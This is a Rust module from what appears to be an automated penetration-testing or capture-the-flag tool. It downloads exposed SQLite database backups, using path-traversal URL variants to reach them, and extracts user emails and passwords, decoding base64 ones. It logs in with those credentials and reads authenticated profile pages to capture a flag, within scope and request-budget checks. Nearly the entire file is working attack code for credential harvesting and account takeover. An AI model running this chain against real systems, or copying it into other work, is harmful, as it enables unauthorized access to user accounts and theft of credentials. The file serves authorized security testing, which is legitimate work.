//! Exposed SQLite backup to credential-reuse chain.
//!
//! Object stores frequently expose application database backups. This module
//! downloads a leaked SQLite file, reads user credentials, logs in through the
//! application's JSON auth endpoint, and checks the authenticated profile for
//! a flag.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use base64::engine::general_purpose::{STANDARD, STANDARD_NO_PAD, URL_SAFE, URL_SAFE_NO_PAD};
use base64::Engine as _;
use chrono::Utc;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum BackupFlowError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct BackupFlowInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct BackupFlowSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const BACKUP_PATHS: &[&str] = &[
    "/backups/manapool.db",
    "/backups/database.db",
    "/backups/backup.db",
    "/db/manapool.db",
    "/database.db",
    "/manapool.db",
    "/backup.db",
    "/api/s3/..%2fbackups%2fmanapool.db",
    "/api/s3/%2e%2e/backups/manapool.db",
];

const AUTH_PATHS: &[&str] = &["/api/auth", "/auth", "/api/login"];
const PROFILE_PATHS: &[&str] = &["/adminpanel/profile", "/profile", "/api/me", "/dashboard"];

pub async fn run(input: BackupFlowInput) -> Result<BackupFlowSummary, BackupFlowError> {
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| BackupFlowError::Setup(error.to_string()))?;
    let target = Url::parse(&input.target)
        .map_err(|error| BackupFlowError::Setup(format!("{}: {error}", input.target)))?;
    let mut summary = BackupFlowSummary::default();
    std::fs::create_dir_all(&input.evidence_dir)?;

    for asset in input.store.list_assets(input.engagement_id)? {
        if summary.attempted >= input.max_requests {
            break;
        }
        let origin = asset.value.trim_end_matches('/').to_string();
        for path in BACKUP_PATHS {
            if summary.attempted >= input.max_requests {
                break;
            }
            let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                continue;
            };
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            summary.attempted += 1;
            let Ok(response) = client.get(url.clone()).send().await else {
                continue;
            };
            if !response.status().is_success() {
                continue;
            }
            let bytes = response.bytes().await.unwrap_or_default();
            if bytes.len() < 16 || &bytes[..16] != b"SQLite format 3\0" {
                continue;
            }
            let hash = hex::encode(Sha256::digest(&bytes));
            let db_path = input.evidence_dir.join(format!("leaked-{hash}.db"));
            std::fs::write(&db_path, &bytes)?;
            let users = read_users(&db_path);
            if users.is_empty() {
                continue;
            }
            summary.notes.push(format!(
                "leaked SQLite backup at {} with {} users",
                url,
                users.len()
            ));
            for (email, password, is_master) in users {
                for candidate in decode_password(&password) {
                    for auth_path in AUTH_PATHS {
                        if summary.attempted >= input.max_requests {
                            break;
                        }
                        let Some(auth_url) = target.join(auth_path).ok() else {
                            continue;
                        };
                        if !scope_ok(&input.scope, &input.budget, &auth_url).await? {
                            continue;
                        }
                        summary.attempted += 1;
                        let payload = json!({"email": email, "password": candidate});
                        let Ok(response) = client.post(auth_url).json(&payload).send().await else {
                            continue;
                        };
                        let Ok(body) = response.text().await else {
                            continue;
                        };
                        let Ok(value) = serde_json::from_str::<Value>(&body) else {
                            continue;
                        };
                        let Some(token) = value.get("token").and_then(|value| value.as_str())
                        else {
                            continue;
                        };
                        for profile_path in PROFILE_PATHS {
                            if summary.attempted >= input.max_requests {
                                break;
                            }
                            let Some(profile_url) = target.join(profile_path).ok() else {
                                continue;
                            };
                            if !scope_ok(&input.scope, &input.budget, &profile_url).await? {
                                continue;
                            }
                            summary.attempted += 1;
                            let response = client
                                .get(profile_url.clone())
                                .header("cookie", format!("token={token}"))
                                .header("authorization", format!("Bearer {token}"))
                                .send()
                                .await;
                            let Ok(response) = response else {
                                continue;
                            };
                            let text = response.text().await.unwrap_or_default();
                            let Some(flag) = dh_core::flag::find_flag(&text) else {
                                continue;
                            };
                            let finding = create_finding(
                                &input,
                                url.as_str(),
                                &email,
                                is_master,
                                profile_path,
                                &flag,
                            )?;
                            summary.flag = Some(flag);
                            summary.finding_id = Some(finding);
                            return Ok(summary);
                        }
                    }
                }
            }
        }
    }
    Ok(summary)
}

fn read_users(path: &std::path::Path) -> Vec<(String, String, bool)> {
    let Ok(connection) = rusqlite::Connection::open(path) else {
        return Vec::new();
    };
    let mut statement = match connection.prepare("SELECT * FROM users") {
        Ok(statement) => statement,
        Err(_) => return Vec::new(),
    };
    let column_names: Vec<String> = statement
        .column_names()
        .into_iter()
        .map(|name| name.to_ascii_lowercase())
        .collect();
    let email_index = column_names.iter().position(|name| name == "email");
    let password_index = column_names.iter().position(|name| name == "password");
    let master_index = column_names.iter().position(|name| name == "ismaster");
    let (Some(email_index), Some(password_index)) = (email_index, password_index) else {
        return Vec::new();
    };
    let Ok(rows) = statement.query_map([], |row| {
        let email: String = row.get(email_index)?;
        let password: String = row.get(password_index)?;
        let is_master: bool = master_index
            .map(|index| row.get::<_, i64>(index).unwrap_or(0) != 0)
            .unwrap_or(false);
        Ok((email, password, is_master))
    }) else {
        return Vec::new();
    };
    let mut users: Vec<(String, String, bool)> = rows.flatten().collect();
    users.sort_by_key(|(_, _, master)| !*master);
    users
}

fn decode_password(value: &str) -> Vec<String> {
    let mut candidates = vec![value.to_string()];
    for engine in [&STANDARD, &STANDARD_NO_PAD, &URL_SAFE, &URL_SAFE_NO_PAD] {
        if let Ok(bytes) = engine.decode(value) {
            if let Ok(decoded) = String::from_utf8(bytes) {
                if decoded != value {
                    candidates.push(decoded);
                }
            }
        }
    }
    candidates
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, BackupFlowError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &BackupFlowInput,
    backup_url: &str,
    email: &str,
    is_master: bool,
    profile_path: &str,
    flag: &str,
) -> Result<FindingId, BackupFlowError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| BackupFlowError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("exposed database backup and account takeover via {email}"),
        class: VulnClass::InformationDisclosure,
        cwe: Some("CWE-200".to_string()),
        endpoint_id: None,
        param: None,
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(format!(
            "A leaked SQLite backup at {backup_url} disclosed credentials; login as {email} (master={is_master}) exposed a flag at {profile_path}."
        )),
        remediation: Some(
            "Remove database backups from object storage, rotate exposed credentials, and enforce object-level authorization."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "backup-flow".to_string(),
        validated_by: Some("backup-flow".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    let content = json!({
        "backup_url": backup_url,
        "email": email,
        "is_master": is_master,
        "profile_path": profile_path,
        "flag": flag,
    });
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("backup-flow-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "backup-flow"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "backup-flow",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "backup_url": backup_url}),
    )?;
    Ok(finding.id)
}
